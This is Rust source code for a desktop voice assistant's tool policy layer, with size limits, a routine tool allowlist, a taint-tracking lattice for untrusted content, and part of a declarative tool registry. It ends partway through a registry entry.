//! Layer-1 pure tool policy, declarative tool registry, Denning information-flow taint lattice,
//! per-turn LLM security policy, parallel-batch isolation guard, and strict argument validators.
//!
//! Architectural invariant: this module depends ONLY on Layer-0/1 leaves (`crate::fs_safe`,
//! `crate::types`) and NEVER imports `actions`, `brain`, `browser`, `files`, `jobs`, `ledger`,
//! `memory`, `os_tools`, or `vision`.

pub(crate) mod outcomes;
mod scope;
pub(crate) use scope::quoted_request;
pub use scope::RequestScope;

use std::fmt;
use std::net::IpAddr;
use std::ops::{BitAnd, BitAndAssign, BitOr, BitOrAssign};
use std::path::Path;
use std::str::FromStr;
use std::sync::atomic::{AtomicBool, AtomicU16, AtomicUsize, Ordering};

use serde_json::{json, Value};
use tracing::warn;
use url::Url;

use crate::fs_safe::expand_tilde_path;
use crate::types::{
    JobControlAction, JobEffort, JobMode, RiskClass, RuntimeMode, ToolCall, ToolOrigin, ToolResult,
    ToolSpec,
};

// ============================================================================
// Canonical Policy & Validation Constants
// ============================================================================

/// Maximum UTF-8 bytes returned from `read_clipboard` (spec Section 4: capped at 4 KB).
pub const MAX_CLIPBOARD_BYTES: usize = 4096;

/// Maximum UTF-8 bytes of untrusted `full_response` returned to the LLM from `get_job_details`.
pub const MAX_JOB_LLM_RESPONSE_BYTES: usize = 4096;

/// Maximum UTF-8 bytes of untrusted web page text returned to the LLM from `browser_read_page`.
pub const MAX_BROWSER_PAGE_TEXT_BYTES: usize = 6000;

/// Maximum UTF-8 bytes for a delegated goal or follow-up message.
pub const MAX_JOB_GOAL_BYTES: usize = 4000;

/// Maximum number of local file search hits rendered on the on-screen file-results A2UI card
/// (and therefore the strict upper bound for user-spoken ordinal pinning in `LlmTurnPolicy`).
pub const MAX_VISIBLE_FILE_RESULTS_CARD_ITEMS: usize = 5;

/// Default calibrated `requests_file_edits` probability below which LLM `delegate_task(execute)`
/// is deterministically downgraded to read-only `plan` mode.
pub const DEFAULT_DECISION_EDIT_VETO_THRESHOLD: f64 = 0.20;

/// Maximum Unicode scalar characters permitted in a single memory `content` field.
pub const MAX_MEMORY_CONTENT_CHARS: usize = 400;

/// Maximum Unicode scalar characters permitted in a memory `category` field.
pub const MAX_MEMORY_CATEGORY_CHARS: usize = 32;

/// Maximum sanitized characters for a routine trigger phrase.
pub const MAX_ROUTINE_TRIGGER_CHARS: usize = 96;

/// Minimum allowed countdown timer duration in seconds (5 seconds).
pub const MIN_TIMER_DURATION_SECS: u64 = 5;

/// Maximum allowed countdown timer duration in seconds (24 hours).
pub const MAX_TIMER_DURATION_SECS: u64 = 86_400;

/// Maximum characters allowed for an optional `screen_inspect` user question.
pub const MAX_SCREEN_QUESTION_CHARS: usize = 400;

/// Maximum characters allowed for a `web_search` query.
pub const MAX_WEB_SEARCH_QUERY_CHARS: usize = 300;

/// Maximum UTF-8 payload accepted by `write_clipboard` (64 KiB).
pub const MAX_WRITE_CLIPBOARD_BYTES: usize = 64 * 1024;

/// Default pixel delta for `window_arrange(action="resize")`.
pub const DEFAULT_WINDOW_RESIZE_PX: i64 = 160;
/// Minimum pixel delta for `window_arrange(action="resize")`.
pub const MIN_WINDOW_RESIZE_PX: i64 = 40;
/// Maximum pixel delta for `window_arrange(action="resize")`.
pub const MAX_WINDOW_RESIZE_PX: i64 = 600;

/// Strict allowlist of safe, non-destructive local desktop tools permitted inside voice routines.
///
/// Explicitly EXCLUDES: `mic_mute_toggle`, `delegate_task`, `control_job`, `system_suspend`, `system_lock`,
/// `window_close_active`, `write_clipboard`, `read_clipboard`, `open_url`, `screen_inspect`,
/// `web_search`, `browser_*`, and `memory_*`.
pub const ROUTINE_ALLOWED_TOOLS: &[&str] = &[
    "workspace_switch",
    "window_focus_app",
    "window_toggle_fullscreen",
    "workspace_layout_toggle",
    "window_arrange",
    "monitor_control",
    "volume_adjust",
    "volume_mute_toggle",
    "brightness_adjust",
    "media_control",
    "audio_device",
    "bluetooth_control",
    "nightlight_toggle",
    "dnd_toggle",
    "theme_set",
    "omarchy_utility",
    "launch_app",
];

/// Returns `true` iff `tool_name` is in the strict safe-local routine allowlist.
pub fn is_routine_tool_allowed(tool_name: &str) -> bool {
    ROUTINE_ALLOWED_TOOLS.contains(&tool_name)
}

// ============================================================================
// Denning (1976) Information-Flow Taint Join-Semilattice
// ============================================================================

/// Canonical Denning (1976) information-flow taint join-semilattice `(TaintFlags, ⊥, ⊔, ⊑)`.
///
/// Encodes all 8 orthogonal untrusted-content provenance bits in a compact `u16` bitmask:
/// - Bottom (`⊥`): [`TaintFlags::NONE`] (`0`)
/// - Join (`⊔`): bitwise OR (`|` / [`TaintFlags::join`])
/// - Partial order (`⊑`): [`TaintFlags::is_subset_of`] / [`TaintFlags::contains`]
/// - Top (`⊤`): [`TaintFlags::ALL`] (`0x00FF`)
#[derive(Clone, Copy, PartialEq, Eq, Hash, Default)]
pub struct TaintFlags(u16);

impl TaintFlags {
    /// Bottom element (`⊥`): no untrusted content observed.
    pub const NONE: Self = Self(0);
    /// Untrusted clipboard text read via `read_clipboard`.
    pub const CLIPBOARD: Self = Self(1 << 0);
    /// Untrusted delegated-job output read via `get_job_details`.
    pub const JOB_OUTPUT: Self = Self(1 << 1);
    /// Browser navigation, tab switch, or badge overlay (`browser_navigate`, `browser_switch_tab`,
    /// `browser_badges(action="show" | "hide")`).
    pub const BROWSER_NAV: Self = Self(1 << 2);
    /// Untrusted browser page/tab/DOM/media content (`browser_read_page`, `browser_list_tabs`,
    /// `browser_act`, `browser_badges(action="click")`, `browser_copy_page`, `browser_media`,
    /// `browser_tab_control`).
    pub const BROWSER_CONTENT: Self = Self(1 << 3);
    /// Untrusted screen capture analysis via `screen_inspect`.
    pub const SCREEN: Self = Self(1 << 4);
    /// Untrusted live web search results via `web_search`.
    pub const WEB_SEARCH: Self = Self(1 << 5);
    /// Untrusted local inspection/file-content/recalled-turn/Bluetooth/routine payload.
    pub const LOCAL_CONTENT: Self = Self(1 << 6);
    /// Untrusted local filenames/paths returned by `file_find` (`count > 0`).
    pub const FILE_METADATA: Self = Self(1 << 7);

    /// Composite mask for any browser taint (`BROWSER_NAV | BROWSER_CONTENT`).
    pub const BROWSER_ANY: Self = Self(Self::BROWSER_NAV.0 | Self::BROWSER_CONTENT.0);

    /// Composite mask for strict default-deny taint classes that block every follow-up tool.
    pub const STRICT_DENY_ALL: Self =
        Self(Self::CLIPBOARD.0 | Self::SCREEN.0 | Self::WEB_SEARCH.0 | Self::LOCAL_CONTENT.0);

    /// Top element (`⊤`): join of all 8 taint provenance flags.
    pub const ALL: Self = Self(
        Self::CLIPBOARD.0
            | Self::JOB_OUTPUT.0
            | Self::BROWSER_NAV.0
            | Self::BROWSER_CONTENT.0
            | Self::SCREEN.0
            | Self::WEB_SEARCH.0
            | Self::LOCAL_CONTENT.0
            | Self::FILE_METADATA.0,
    );

    /// Composite mask for all taint flags other than [`Self::FILE_METADATA`].
    pub const NON_FILE_METADATA: Self = Self(Self::ALL.0 & !Self::FILE_METADATA.0);

    /// Returns the empty bottom element (`TaintFlags::NONE`).
    pub const fn empty() -> Self {
        Self::NONE
    }

    /// Constructs `TaintFlags` from raw bits, truncating any undefined upper bits.
    pub const fn from_bits_truncate(bits: u16) -> Self {
        Self(bits & Self::ALL.0)
    }

    /// Returns the raw `u16` bitmask representation.
    pub const fn bits(self) -> u16 {
        self.0
    }

    /// Returns `true` iff no taint bits are set (`self == TaintFlags::NONE`).
    pub const fn is_empty(self) -> bool {
        self.0 == 0
    }

    /// Lattice join (`self ⊔ other`).
    pub const fn join(self, other: Self) -> Self {
        Self(self.0 | other.0)
    }

    /// Lattice meet (`self ⊓ other`).
    pub const fn intersection(self, other: Self) -> Self {
        Self(self.0 & other.0)
    }

    /// Returns `true` iff every bit in `other` is set in `self` (`other ⊑ self`).
    pub const fn contains(self, other: Self) -> bool {
        (self.0 & other.0) == other.0
    }

    /// Partial order check (`self ⊑ other`).
    pub const fn is_subset_of(self, other: Self) -> bool {
        other.contains(self)
    }

    /// Returns `true` iff `self` and `other` share at least one taint bit.
    pub const fn intersects(self, other: Self) -> bool {
        (self.0 & other.0) != 0
    }
}

impl BitOr for TaintFlags {
    type Output = Self;

    fn bitor(self, rhs: Self) -> Self::Output {
        self.join(rhs)
    }
}

impl BitOrAssign for TaintFlags {
    fn bitor_assign(&mut self, rhs: Self) {
        self.0 |= rhs.0;
    }
}

impl BitAnd for TaintFlags {
    type Output = Self;

    fn bitand(self, rhs: Self) -> Self::Output {
        self.intersection(rhs)
    }
}

impl BitAndAssign for TaintFlags {
    fn bitand_assign(&mut self, rhs: Self) {
        self.0 &= rhs.0;
    }
}

impl fmt::Debug for TaintFlags {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "TaintFlags({self})")
    }
}

impl fmt::Display for TaintFlags {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        if self.is_empty() {
            return f.write_str("NONE");
        }
        const NAMES: &[(TaintFlags, &str)] = &[
            (TaintFlags::CLIPBOARD, "CLIPBOARD"),
            (TaintFlags::JOB_OUTPUT, "JOB_OUTPUT"),
            (TaintFlags::BROWSER_NAV, "BROWSER_NAV"),
            (TaintFlags::BROWSER_CONTENT, "BROWSER_CONTENT"),
            (TaintFlags::SCREEN, "SCREEN"),
            (TaintFlags::WEB_SEARCH, "WEB_SEARCH"),
            (TaintFlags::LOCAL_CONTENT, "LOCAL_CONTENT"),
            (TaintFlags::FILE_METADATA, "FILE_METADATA"),
        ];
        let mut first = true;
        for &(flag, label) in NAMES {
            if self.contains(flag) {
                if !first {
                    f.write_str(" | ")?;
                }
                f.write_str(label)?;
                first = false;
            }
        }
        Ok(())
    }
}

/// Lock-free monotone atomic [`TaintFlags`] cell backed by a single [`std::sync::atomic::AtomicU16`].
///
/// Exposes ONLY monotone [`Self::join`] (`fetch_or`) — taint bits can never be cleared or
/// downgraded, guaranteeing single-atomic cross-thread visibility without torn multi-bool states.
pub struct AtomicTaintFlags(AtomicU16);

impl Default for AtomicTaintFlags {
    fn default() -> Self {
        Self::new(TaintFlags::NONE)
    }
}

impl fmt::Debug for AtomicTaintFlags {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_tuple("AtomicTaintFlags")
            .field(&self.load())
            .finish()
    }
}

impl AtomicTaintFlags {
    /// Creates a new monotone atomic taint cell initialized to `initial`.
    pub const fn new(initial: TaintFlags) -> Self {
        Self(AtomicU16::new(initial.bits()))
    }

    /// Atomically loads the current taint bitmask (`Ordering::SeqCst`).
    pub fn load(&self) -> TaintFlags {
        TaintFlags::from_bits_truncate(self.0.load(Ordering::SeqCst))
    }

    /// Monotonically joins `flags` (`self <- self ⊔ flags`) via a single atomic `fetch_or`,
    /// returning the taint state observed immediately prior to the join.
    pub fn join(&self, flags: TaintFlags) -> TaintFlags {
        let prev = self.0.fetch_or(flags.bits(), Ordering::SeqCst);
        TaintFlags::from_bits_truncate(prev)
    }
}

/// Returns the canonical conversation-history scrubbing placeholder for a turn's [`TaintFlags`],
/// or `None` when the turn is completely untainted (`TaintFlags::NONE`).
///
/// Guarantees every non-empty taint state (`bits != 0`) maps to `Some(...)`, preventing any
/// untrusted tool-derived reply from leaking back into multi-turn `ConversationHistory`.
pub const fn history_scrub_note(taint: TaintFlags) -> Option<&'static str> {
    if taint.is_empty() {
        return None;
    }
    if taint.intersects(TaintFlags::BROWSER_ANY) {
        Some("[Answered using web page content; untrusted browser content omitted from history.]")
    } else if taint.contains(TaintFlags::SCREEN) {
        Some("[Answered using live screen capture; untrusted screen content omitted from history.]")
    } else if taint.contains(TaintFlags::WEB_SEARCH) {
        Some("[Answered using web search results; untrusted search content omitted from history.]")
    } else if taint.contains(TaintFlags::LOCAL_CONTENT) {
        Some(
            "[Answered using local system or file inspection; untrusted local content omitted from history.]",
        )
    } else if taint.contains(TaintFlags::FILE_METADATA) {
        Some("[Answered using local file search; untrusted file metadata omitted from history.]")
    } else if taint.contains(TaintFlags::JOB_OUTPUT) && taint.contains(TaintFlags::CLIPBOARD) {
        Some(
            "[Answered using clipboard and background job details; untrusted outputs omitted from history.]",
        )
    } else if taint.contains(TaintFlags::JOB_OUTPUT) {
        Some(
            "[Summarized background job details for the user; untrusted job output omitted from history.]",
        )
    } else if taint.contains(TaintFlags::CLIPBOARD) {
        Some(
            "[Summarized clipboard content for the user; untrusted clipboard text omitted from history.]",
        )
    } else {
        Some("[Answered using untrusted tool output; untrusted content omitted from history.]")
    }
}

// ============================================================================
// Pure Value Types & Declarative Registry Metadata
// ============================================================================

/// Validated speaker volume adjustment request.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum VolumeDelta {
    Raise,
    Lower,
    RelativePlus(u8),
    RelativeMinus(u8),
    AbsolutePercent(u8),
}

/// Validated speaker mute request.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum MuteAction {
    Toggle,
    Mute,
    Unmute,
}

/// Validated MPRIS D-Bus media action.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum MediaAction {
    PlayPause,
    Play,
    Pause,
    Next,
    Previous,
}

impl MediaAction {
    pub(crate) fn dbus_method(self) -> &'static str {
        match self {
            Self::PlayPause => "PlayPause",
            Self::Play => "Play",
            Self::Pause => "Pause",
            Self::Next => "Next",
            Self::Previous => "Previous",
        }
    }

    pub(crate) fn spoken_summary(self) -> &'static str {
        match self {
            Self::PlayPause => "Toggled media playback.",
            Self::Play => "Resumed media playback.",
            Self::Pause => "Paused media playback.",
            Self::Next => "I requested the next track.",
            Self::Previous => "I requested the previous track.",
        }
    }
}

/// Permission comes from this utterance, never from tool arguments, prior
/// conversation, window titles or retrieved content. A monitor is opt-in.
pub fn requested_screen_target(transcript: &str) -> Option<ScreenTarget> {
    if withholds_action(transcript) {
        return None;
    }
    let lower = crate::utterance::strip_wake_prefix(transcript)
        .trim()
        .to_ascii_lowercase()
        .replace('’', "'");
    if [
        "don't", "do not", "never ", "instead", "except ", "without ", "cancel", "not ",
    ]
    .iter()
    .any(|negation| lower.contains(negation))
    {
        return None;
    }
    let mut text = lower.as_str();
    while let Some(rest) = ["can you ", "could you ", "would you ", "please "]
        .iter()
        .find_map(|prefix| text.strip_prefix(prefix))
    {
        text = rest;
    }
    let rest = [
        "inspect ",
        "describe ",
        "read ",
        "look at ",
        "analyze ",
        "analyse ",
        "examine ",
        "what is on ",
        "what's on ",
        "what do you see on ",
    ]
    .iter()
    .find_map(|prefix| text.strip_prefix(prefix))?;
    let rest = rest.strip_prefix("only ").unwrap_or(rest);
    let rest = ["my ", "the "]
        .iter()
        .find_map(|p| rest.strip_prefix(p))
        .unwrap_or(rest);
    let matches_scope = |s: &str| {
        rest.strip_prefix(s).is_some_and(|tail| {
            tail.is_empty()
                || tail.starts_with(['.', '?', '!', ',', ':'])
                || tail.starts_with(" and ")
                || tail.starts_with(" for ")
                || tail.starts_with(" please")
        })
    };
    if [
        "active window",
        "current window",
        "focused window",
        "this window",
    ]
    .iter()
    .any(|scope| matches_scope(scope))
    {
        return Some(ScreenTarget::ActiveWindow);
    }
    if ["entire", "whole", "full"].iter().any(|size| {
        ["monitor", "screen", "display"]
            .iter()
            .any(|surface| matches_scope(&format!("{size} {surface}")))
    }) {
        return Some(ScreenTarget::Monitor);
    }
    None
}

/// Target scope for `screen_inspect`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ScreenTarget {
    ActiveWindow,
    Monitor,
}

impl ScreenTarget {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::ActiveWindow => "active_window",
            Self::Monitor => "monitor",
        }
    }
}

/// Validated scale argument for `monitor_control(action="scale")`.
#[derive(Debug, Clone, PartialEq)]
pub enum MonitorScaleArg {
    Up,
    Down,
    Numeric(f64),
}

/// Validated value argument for `omarchy_utility(action="keyboard_brightness")`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum KeyboardBrightnessArg {
    Up,
    Down,
    Cycle,
    Off,
    Restore,
    Percent(u8),
}

/// Validated arguments for `file_find`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ValidatedFileFindArgs {
    pub query: String,
    pub kind: Option<String>,
    pub folder: Option<String>,
    pub search_content: bool,
    pub limit: usize,
}

/// Errors returned when validating a tool name or JSON arguments against [`TOOL_REGISTRY`].
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum ActionError {
    #[error("unknown tool '{0}'")]
    UnknownTool(String),
    #[error("{0}")]
    InvalidArgs(String),
}

/// Execution backend family for a registered tool in [`TOOL_REGISTRY`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ToolBackend {
    Desktop,
    Job,
    Browser,
    AssistantMoat,
    File,
}

/// Declarative taint classification rule for a registered tool in [`TOOL_REGISTRY`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ToolTaintRule {
    /// Produces no untrusted taint on its own (unless `data["taint_untrusted"] == true`).
    None,
    /// Always produces the specified [`TaintFlags`] when `ok == true`.
    StaticOnOk(TaintFlags),
    /// Browser navigation/tab switch (`BROWSER_NAV` on `ok == true`).
    BrowserNav,
    /// Browser content inspection (`BROWSER_NAV | BROWSER_CONTENT` on `ok == true`).
    BrowserContent,
    /// `browser_act`: `BROWSER_NAV | BROWSER_CONTENT` on `ok == true` OR when structured
    /// untrusted page metadata is present (`data.is_some()`).
    BrowserAct,
    /// `browser_badges`: `show` / `hide` produce `BROWSER_NAV` on `ok == true`; `click` (or any
    /// other/missing action, fail-closed) produces `BROWSER_NAV | BROWSER_CONTENT` on `ok == true`.
    BrowserBadges,
    /// `file_find`: `FILE_METADATA` when `count > 0` / non-empty `hits` / missing hit fields;
    /// escalates to `FILE_METADATA | LOCAL_CONTENT` when `search_content == true` or snippets exist.
    FileFind,
    /// `memory_recall`: `LOCAL_CONTENT` when recalled past turns were returned (or missing fields).
    MemoryRecall,
    /// `bluetooth_control`: `LOCAL_CONTENT` for `list`/`status`, device names in `data`,
    /// `taint_untrusted`, or missing structured `data` on non-power actions.
    BluetoothControl,
    /// `routine_run`: propagates `LOCAL_CONTENT` whenever `data["taint_untrusted"] == true`.
    RoutineRun,
}

/// Declarative parallel-batch isolation policy for a registered tool in [`TOOL_REGISTRY`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum BatchIsolation {
    /// Standard tool with no special batch-owner isolation.
    Standard,
    /// Untrusted-content reader: in a multi-call batch, only same-tool sibling calls are allowed.
    SameToolOnly,
    /// `get_job_details`: in a multi-call batch, only job-taint-safe read-only tools are allowed.
    JobDetails,
    /// `bluetooth_control`: acts as `SameToolOnly` for non-power actions.
    BluetoothConditional,
    /// Browser tool: restricts mixed batches to browser tools + browser-taint-safe read-only tools.
    Browser,
    /// At most ONE invocation permitted per parallel batch (e.g. `file_open`).
    AtMostOnePerBatch,
}

/// Declarative static metadata for a single verified Orca tool.
///
/// [`TOOL_REGISTRY`] is the single source of truth for tool declarations/schemas,
/// [`tool_risk`], [`is_privacy_sensitive_tool_name`], privacy-mode declaration filtering,
/// backend routing, canonical [`classify_tool_call_taint`], parallel-batch isolation,
/// and argument validation.
#[derive(Clone, Copy)]
pub struct ToolRegistryEntry {
    pub name: &'static str,
    pub risk: RiskClass,
    pub llm_eligible: bool,
    pub omit_in_privacy_mode: bool,
    pub privacy_sensitive: bool,
    pub description: &'static str,
    pub parameters_schema: fn() -> Value,
    pub validate: fn(&Value) -> Result<(), ActionError>,
    pub backend: ToolBackend,
    pub tainting: bool,
    pub taint_rule: ToolTaintRule,
    pub batch_isolation: BatchIsolation,
    pub browser_content: bool,
    pub allowed_under_browser_taint: bool,
    pub allowed_under_job_output_taint: bool,
    dry_run: fn(&Value) -> Result<String, ActionError>,
}

impl fmt::Debug for ToolRegistryEntry {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("ToolRegistryEntry")
            .field("name", &self.name)
            .field("risk", &self.risk)
            .field("llm_eligible", &self.llm_eligible)
            .field("omit_in_privacy_mode", &self.omit_in_privacy_mode)
            .field("privacy_sensitive", &self.privacy_sensitive)
            .field("backend", &self.backend)
            .field("tainting", &self.tainting)
            .field("taint_rule", &self.taint_rule)
            .field("batch_isolation", &self.batch_isolation)
            .field("browser_content", &self.browser_content)
            .field(
                "allowed_under_browser_taint",
                &self.allowed_under_browser_taint,
            )
            .field(
                "allowed_under_job_output_taint",
                &self.allowed_under_job_output_taint,
            )
            .finish_non_exhaustive()
    }
}

impl ToolRegistryEntry {
    /// Materializes a runtime [`ToolSpec`] from this declarative registry entry.
    pub fn to_tool_spec(&self) -> ToolSpec {
        ToolSpec {
            name: self.name.to_string(),
            description: self.description.to_string(),
            parameters: (self.parameters_schema)(),
            risk: self.risk,
        }
    }

    /// Validates `args` and returns the deterministic dry-run summary string.
    pub fn validate_dry_run(&self, args: &Value) -> Result<String, ActionError> {
        (self.dry_run)(args)
    }
}

macro_rules! registry_entry {
    (
        name: $name:expr,
        risk: $risk:expr,
        llm_eligible: $llm_eligible:expr,
        omit_in_privacy_mode: $omit_in_privacy_mode:expr,
        privacy_sensitive: $privacy_sensitive:expr,
        backend: $backend:expr,
        tainting: $tainting:expr,
        taint_rule: $taint_rule:expr,
        batch_isolation: $batch_isolation:expr,
        browser_content: $browser_content:expr,
        allowed_under_browser_taint: $allowed_under_browser_taint:expr,
        allowed_under_job_output_taint: $allowed_under_job_output_taint:expr,
        description: $description:expr,
        schema: $schema:expr,
        validate: $validator:path $(,)?
    ) => {
        ToolRegistryEntry {
            name: $name,
            risk: $risk,
            llm_eligible: $llm_eligible,
            omit_in_privacy_mode: $omit_in_privacy_mode,
            privacy_sensitive: $privacy_sensitive,
            description: $description,
            parameters_schema: $schema,
            validate: |args: &Value| {
                ensure_args_object_or_null(args).map_err(ActionError::InvalidArgs)?;
                $validator(args)
                    .map(|_| ())
                    .map_err(ActionError::InvalidArgs)
            },
            backend: $backend,
            tainting: $tainting,
            taint_rule: $taint_rule,
            batch_isolation: $batch_isolation,
            browser_content: $browser_content,
            allowed_under_browser_taint: $allowed_under_browser_taint,
            allowed_under_job_output_taint: $allowed_under_job_output_taint,
            dry_run: |args: &Value| {
                ensure_args_object_or_null(args).map_err(ActionError::InvalidArgs)?;
                $validator(args).map_err(ActionError::InvalidArgs)
            },
        }
    };
    (
        name: $name:expr,
        risk: $risk:expr,
        llm_eligible: $llm_eligible:expr,
        omit_in_privacy_mode: $omit_in_privacy_mode:expr,
        privacy_sensitive: $privacy_sensitive:expr,
        backend: $backend:expr,
        tainting: $tainting:expr,
        taint_rule: $taint_rule:expr,
        batch_isolation: $batch_isolation:expr,
        browser_content: $browser_content:expr,
        allowed_under_browser_taint: $allowed_under_browser_taint:expr,
        allowed_under_job_output_taint: $allowed_under_job_output_taint:expr,
        description: $description:expr,
        schema: $schema:expr,
        dry_run_msg: $msg:expr $(,)?
    ) => {
        ToolRegistryEntry {
            name: $name,
            risk: $risk,
            llm_eligible: $llm_eligible,
            omit_in_privacy_mode: $omit_in_privacy_mode,
            privacy_sensitive: $privacy_sensitive,
            description: $description,
            parameters_schema: $schema,
            validate: |args: &Value| {
                ensure_args_object_or_null(args).map_err(ActionError::InvalidArgs)
            },
            backend: $backend,
            tainting: $tainting,
            taint_rule: $taint_rule,
            batch_isolation: $batch_isolation,
            browser_content: $browser_content,
            allowed_under_browser_taint: $allowed_under_browser_taint,
            allowed_under_job_output_taint: $allowed_under_job_output_taint,
            dry_run: |args: &Value| {
                ensure_args_object_or_null(args).map_err(ActionError::InvalidArgs)?;
                Ok(($msg).to_string())
            },
        }
    };
}

/// Single declarative source of truth for all 61 verified Orca tools.
pub const TOOL_REGISTRY: &[ToolRegistryEntry] = &[
    registry_entry! {
        name: "workspace_switch",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Switch to workspace 1-100.",
        schema: || json!({
            "type": "object",
            "properties": {
                "workspace": {
                    "type": "integer",
                    "description": "Workspace 1-100.",
                    "minimum": 1,
                    "maximum": 100
                }
            },
            "required": ["workspace"]
        }),
        validate: validate_workspace_switch_dry_run,
    },
    registry_entry! {
        name: "window_move_workspace",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Move active window to workspace 1-100.",
        schema: || json!({
            "type": "object",
            "properties": {
                "workspace": {
                    "type": "integer",
                    "description": "Target workspace 1-100.",
                    "minimum": 1,
                    "maximum": 100
                }
            },
            "required": ["workspace"]
        }),
        validate: validate_window_move_workspace_dry_run,
    },
    registry_entry! {
        name: "window_focus_app",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Focus open window by app/class or alias (terminal, browser, files, editor).",
        schema: || json!({
            "type": "object",
            "properties": {
                "app_name": {
                    "type": "string",
                    "description": "App name, class, or alias."
                }
            },
            "required": ["app_name"]
        }),
        validate: validate_window_focus_app_dry_run,
    },
    registry_entry! {
        name: "window_close_active",
        risk: RiskClass::ReversibleWarn,
        llm_eligible: false,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Close focused window.",
        schema: empty_params,
        dry_run_msg: "Dry-run: closed the active window.",
    },
    registry_entry! {
        name: "window_press_escape",
        risk: RiskClass::ExplicitOnly,
        llm_eligible: false,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Send a single Escape to the focused app.",
        schema: empty_params,
        dry_run_msg: "Dry-run: pressed Escape.",
    },
    registry_entry! {
        name: "close_video_player",
        risk: RiskClass::ReversibleWarn,
        llm_eligible: false,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Close a foreground video player or a verified active video tab.",
        schema: || json!({"type":"object", "properties":{"youtube":{"type":"boolean"},"tab":{"type":"boolean"}}, "required":[]}),
        validate: validate_close_video,
    },
    registry_entry! {
        name: "window_toggle_fullscreen",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Toggle, enter ('set'), or exit ('unset') active desktop window fullscreen (mode='fullscreen', Super+F), maximized/full-width (mode='maximized', Super+Alt+F), or tiled fake-fullscreen (mode='tiled', Super+Ctrl+F). Defaults to mode='fullscreen', action='toggle'. For a video or YouTube player use browser_media directly. This only changes the surrounding window.",
        schema: || json!({
            "type": "object",
            "properties": {
                "mode": {
                    "type": "string",
                    "enum": ["fullscreen", "maximized", "tiled"],
                    "description": "Default 'fullscreen' (real Super+F). Use 'maximized' for full width (Super+Alt+F) or 'tiled' for tiled fullscreen (Super+Ctrl+F)."
                },
                "action": {
                    "type": "string",
                    "enum": ["toggle", "set", "unset"],
                    "description": "Default 'toggle'. Use 'set' to enter fullscreen/maximized idempotently or 'unset' to exit fullscreen/maximized safely without toggling into fullscreen."
                }
            },
            "required": []
        }),
        validate: validate_window_toggle_fullscreen_dry_run,
    },
    registry_entry! {
        name: "workspace_layout_toggle",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Cycle workspace layout.",
        schema: empty_params,
        dry_run_msg: "Dry-run: toggled workspace layout.",
    },
    registry_entry! {
        name: "volume_adjust",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
        tainting: false,
        taint_rule: ToolTaintRule::None,
        batch_isolation: BatchIsolation::Standard,
        browser_content: false,
        allowed_under_browser_taint: false,
        allowed_under_job_output_taint: false,
        description: "Adjust speaker volume.",
        schema: || json!({
            "type": "object",
            "properties": {
                "delta": {
                    "type": "string",
                    "description": "'raise', 'lower', '+N', '-N', or 'N%' (0-100)."
                }
            },
            "required": ["delta"]
        }),
        validate: validate_volume_adjust_dry_run,
    },
    registry_entry! {
        name: "volume_mute_toggle",
        risk: RiskClass::Safe,
        llm_eligible: true,
        omit_in_privacy_mode: false,
        privacy_sensitive: false,
        backend: ToolBackend::Desktop,
